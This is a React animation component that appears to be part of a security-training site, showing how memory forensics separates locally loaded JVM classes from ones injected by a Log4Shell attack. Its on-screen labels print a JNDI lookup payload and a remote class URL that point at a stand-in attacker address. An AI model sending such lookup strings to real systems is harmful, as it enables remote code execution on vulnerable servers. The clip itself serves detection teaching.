'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';

const FONT = 'ui-monospace, monospace';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'A healthy JVM Metaspace loads classes exclusively from local signed JAR archives on disk',
    story: 'An X-ray of a clean mailroom workbench shows only numbered, company-stamped parcels from the archive.',
    technical: 'Every ClassLoader entry maps to file:/app/WEB-INF/lib/*.jar with verified SHA-256 build provenance.',
  },
  {
    id: 1,
    tag: '02',
    title: 'Log4Shell injects an unbacked remote class or deserialized gadget directly into JVM Metaspace',
    story: 'The X-ray reveals a foreign unmarked metal box assembled straight off an external wire with no local receipt.',
    technical: 'Heap dump / jcmd VM.class_hierarchy shows Exploit loaded via URLClassLoader(http://198.51.100.44:8080/).',
  },
  {
    id: 2,
    tag: '03',
    title: 'Live JVM memory still retains the JndiManager lookup call frame and spawned ProcessImpl handle',
    story: 'Burn marks on the workbench show the exact phone number dialed and the basement radio triggered.',
    technical: 'jmap / Volatility finds java.lang.UNIXProcess / ProcessImpl strings alongside LDAP socket descriptors.',
  },
  {
    id: 3,
    tag: '04',
    title: 'Diffing loaded class origins against the local JAR manifest proves in-memory exploitation',
    story: 'Comparing the workbench X-ray against the warehouse manifest exposes every foreign parcel immediately.',
    technical: 'Alert on any JVM class whose CodeSource URL is remote (http/ldap) or lacks a backing local JAR file.',
  },
];

const CAMERAS = [
  { id: 'WIDE', transform: 'scale(1)' },
  { id: 'CLEAN JVM', transform: 'scale(1.24) translate(102px, -18px)' },
  { id: 'INFECTED', transform: 'scale(1.24) translate(-96px, -18px)' },
  { id: 'VERDICT', transform: 'scale(1.24) translate(-20px, -110px)' },
];

export function Log4jMemoryClassDiffClip() {
  const build = useCallback(({ root, setBeat }: ClipTimelineApi) => {
    const q = (sel: string) => root.querySelectorAll(sel);
    const tl = gsap.timeline();

    tl.set(q('.l4mem-left'), { opacity: 0.35, y: 12 });
    tl.set(q('.l4mem-right'), { opacity: 0.25, y: 12 });
    tl.set(q('.l4mem-row'), { x: -18, opacity: 0 });
    tl.set(q('.l4mem-diff'), { scale: 0.88, opacity: 0, transformOrigin: 'center center' });
    tl.set(q('.l4mem-bar'), { opacity: 0.25, y: 12 });

    tl.addLabel('b0').call(() => setBeat(0), [], 'b0');
    tl.to(q('.l4mem-left'), { opacity: 1, y: 0, duration: clipPace.travel, ease: 'power2.out' }, 'b0');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b1').call(() => setBeat(1), [], 'b1');
    tl.to(q('.l4mem-right'), { opacity: 1, y: 0, duration: 0.45, ease: 'power2.out' }, 'b1');
    tl.to(q('.l4mem-row'), { x: 0, opacity: 1, stagger: 0.14, duration: clipPace.teach, ease: 'power2.out' }, 'b1+=0.12');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b2').call(() => setBeat(2), [], 'b2');
    tl.to(q('.l4mem-diff'), { scale: 1, opacity: 1, duration: clipPace.teach, ease: 'back.out(1.5)' }, 'b2');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b3').call(() => setBeat(3), [], 'b3');
    tl.to(q('.l4mem-bar'), { opacity: 1, y: 0, duration: clipPace.teach, ease: 'power2.out' }, 'b3');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage
      testId="technical-clip-log4j-memory"
      stageLabel="MEMORY FORENSICS"
      mitreId="T1190"
      beats={BEATS}
      cameras={CAMERAS}
      build={build}
    >
      <svg
        viewBox="0 0 1200 640"
        className="block h-full w-full"
        role="img"
        aria-label="JVM Metaspace memory forensics diff comparing clean local JAR classes against remote Exploit.class injection"
      >
        <defs>
          <linearGradient id="l4mem-slate" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#1e293b" />
            <stop offset="100%" stopColor="#09111f" />
          </linearGradient>
          <linearGradient id="l4mem-emerald" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#15803d" />
            <stop offset="100%" stopColor="#14532d" />
          </linearGradient>
          <linearGradient id="l4mem-crimson" x1="0" y1="0" x2="1" y2="0">
            <stop offset="0%" stopColor="#f43f5e" />
            <stop offset="100%" stopColor="#9f1239" />
          </linearGradient>
        </defs>

        <FilmBackdrop prefix="l4mem" />

        <text x="28" y="30" fill="#94a3b8" fontSize="12" fontFamily={FONT} letterSpacing="0.12em">
          JVM METASPACE FORENSICS · SIGNED LOCAL JARS VS REMOTE CLASSLOAD DIFF
        </text>
        <text x="1172" y="30" textAnchor="end" fill="#64748b" fontSize="12" fontFamily={FONT}>
          JCMD · HEAP &amp; CLASSLOADER AUDIT
        </text>

        {/* Left Panel: Clean JVM Metaspace */}
        <g transform="translate(42, 92)">
          <g className="l4mem-left">
            <rect x="0" y="0" width="510" height="386" rx="16" fill="url(#l4mem-slate)" stroke="#22c55e" strokeWidth="2.4" />
            <rect x="18" y="14" width="474" height="36" rx="6" fill="url(#l4mem-emerald)" stroke="#86efac" strokeWidth="1.2" />
            <text x="255" y="37" textAnchor="middle" fill="#dcfce7" fontSize="12.5" fontWeight="700" fontFamily={FONT}>
              CLEAN JVM · LOCAL SIGNED CLASSLOADER
            </text>

            <rect x="22" y="68" width="466" height="68" rx="8" fill="#052e16" stroke="#22c55e" strokeWidth="1.5" />
            <text x="38" y="94" fill="#86efac" fontSize="11" fontWeight="700" fontFamily={FONT}>
              log4j-core-2.17.1.jar (CodeSource: file://)
            </text>
            <text x="38" y="118" fill="#cbd5e1" fontSize="10.2" fontFamily={FONT}>
              Message lookups disabled · JndiManager locked
            </text>

            <rect x="22" y="150" width="466" height="68" rx="8" fill="#052e16" stroke="#22c55e" strokeWidth="1.5" />
            <text x="38" y="176" fill="#86efac" fontSize="11" fontWeight="700" fontFamily={FONT}>
              AppClassLoader · 100% Disk-Backed Classes
            </text>
            <text x="38" y="200" fill="#cbd5e1" fontSize="10.2" fontFamily={FONT}>
              Zero remote URLClassLoader instances active
            </text>

            <rect x="22" y="232" width="466" height="68" rx="8" fill="#052e16" stroke="#22c55e" strokeWidth="1.5" />
            <text x="38" y="258" fill="#86efac" fontSize="11" fontWeight="700" fontFamily={FONT}>
              Runtime.exec / ProcessImpl Count: 0
            </text>
            <text x="38" y="282" fill="#cbd5e1" fontSize="10.2" fontFamily={FONT}>
              Outbound LDAP/RMI sockets: 0
            </text>

            <rect x="22" y="314" width="466" height="54" rx="8" fill="#09111f" stroke="#4ade80" strokeWidth="1.5" />
            <text x="255" y="346" textAnchor="middle" fill="#86efac" fontSize="11.5" fontWeight="700" fontFamily={FONT}>
              VERDICT: VERIFIED LOCAL BYTECODE INTEGRITY
            </text>
          </g>
        </g>

        {/* Center Diff Badge */}
        <g transform="translate(566, 232)">
          <g className="l4mem-diff">
            <rect x="0" y="0" width="68" height="84" rx="12" fill="#312e81" stroke="#a5b4fc" strokeWidth="2.2" />
            <text x="34" y="36" textAnchor="middle" fill="#fde68a" fontSize="13" fontWeight="800" fontFamily={FONT}>
              DIFF
            </text>
            <text x="34" y="60" textAnchor="middle" fill="#fda4af" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
              REMOTE
            </text>
          </g>
        </g>

        {/* Right Panel: Compromised JVM Metaspace */}
        <g transform="translate(648, 92)">
          <g className="l4mem-right">
            <rect x="0" y="0" width="510" height="386" rx="16" fill="url(#l4mem-slate)" stroke="#f43f5e" strokeWidth="2.4" />
            <rect x="18" y="14" width="474" height="36" rx="6" fill="url(#l4mem-crimson)" stroke="#fecdd3" strokeWidth="1.2" />
            <text x="255" y="37" textAnchor="middle" fill="#fff1f2" fontSize="12.5" fontWeight="700" fontFamily={FONT}>
              EXPLOITED JVM · UNBACKED REMOTE BYTECODE
            </text>

            <g transform="translate(22, 68)">
              <g className="l4mem-row">
                <rect x="0" y="0" width="466" height="68" rx="8" fill="#180710" stroke="#f43f5e" strokeWidth="1.8" />
                <text x="16" y="26" fill="#fda4af" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
                  Exploit.class @ Metaspace 0x000000080120A400
                </text>
                <text x="16" y="50" fill="#fde68a" fontSize="10.2" fontFamily={FONT}>
                  CodeSource: http://198.51.100.44:8080/ (UNBACKED)
                </text>
              </g>
            </g>

            <g transform="translate(22, 150)">
              <g className="l4mem-row">
                <rect x="0" y="0" width="466" height="68" rx="8" fill="#180710" stroke="#f59e0b" strokeWidth="1.8" />
                <text x="16" y="26" fill="#fde68a" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
                  Heap String: ${'{'}jndi:ldap://198.51.100.44:1389/a{'}'}
                </text>
                <text x="16" y="50" fill="#f8fafc" fontSize="10.2" fontFamily={FONT}>
                  Retained in Log4j RingBuffer &amp; JndiManager cache
                </text>
              </g>
            </g>

            <g transform="translate(22, 232)">
              <g className="l4mem-row">
                <rect x="0" y="0" width="466" height="68" rx="8" fill="#180710" stroke="#f43f5e" strokeWidth="1.8" />
                <text x="16" y="26" fill="#fda4af" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
                  java.lang.ProcessImpl → /bin/sh (PID 9104)
                </text>
                <text x="16" y="50" fill="#cbd5e1" fontSize="10.2" fontFamily={FONT}>
                  Active child shell pipe bound to attacker C2
                </text>
              </g>
            </g>

            <rect x="22" y="314" width="466" height="54" rx="8" fill="#450a0a" stroke="#fb7185" strokeWidth="1.6" />
            <text x="255" y="346" textAnchor="middle" fill="#fecdd3" fontSize="11.5" fontWeight="700" fontFamily={FONT}>
              VERDICT: IN-MEMORY JNDI REMOTE CLASS EXECUTION
            </text>
          </g>
        </g>

        {/* Bottom Forensic Summary Bar */}
        <g transform="translate(88, 506)">
          <g className="l4mem-bar">
            <rect x="0" y="0" width="1024" height="90" rx="12" fill="#1e1b4b" stroke="#818cf8" strokeWidth="2.4" />
            <rect x="18" y="18" width="158" height="54" rx="8" fill="#312e81" stroke="#a5b4fc" strokeWidth="1.6" />
            <text x="97" y="42" textAnchor="middle" fill="#e0e7ff" fontSize="12" fontWeight="700" fontFamily={FONT}>
              JVM CLASS DIFF
            </text>
            <text x="97" y="60" textAnchor="middle" fill="#fde68a" fontSize="10" fontFamily={FONT}>
              DFIR ARTIFACT
            </text>
            <text x="198" y="40" fill="#e0e7ff" fontSize="13.5" fontWeight="700" fontFamily={FONT}>
              FORENSIC PROOF: Remote URLClassLoader CodeSource + ProcessImpl handles confirm live Log4Shell RCE
            </text>
            <text x="198" y="66" fill="#fde68a" fontSize="11.5" fontFamily={FONT}>
              Even fileless in-memory exploits leave unmistakable classloader origin mismatches inside JVM Metaspace
            </text>
          </g>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
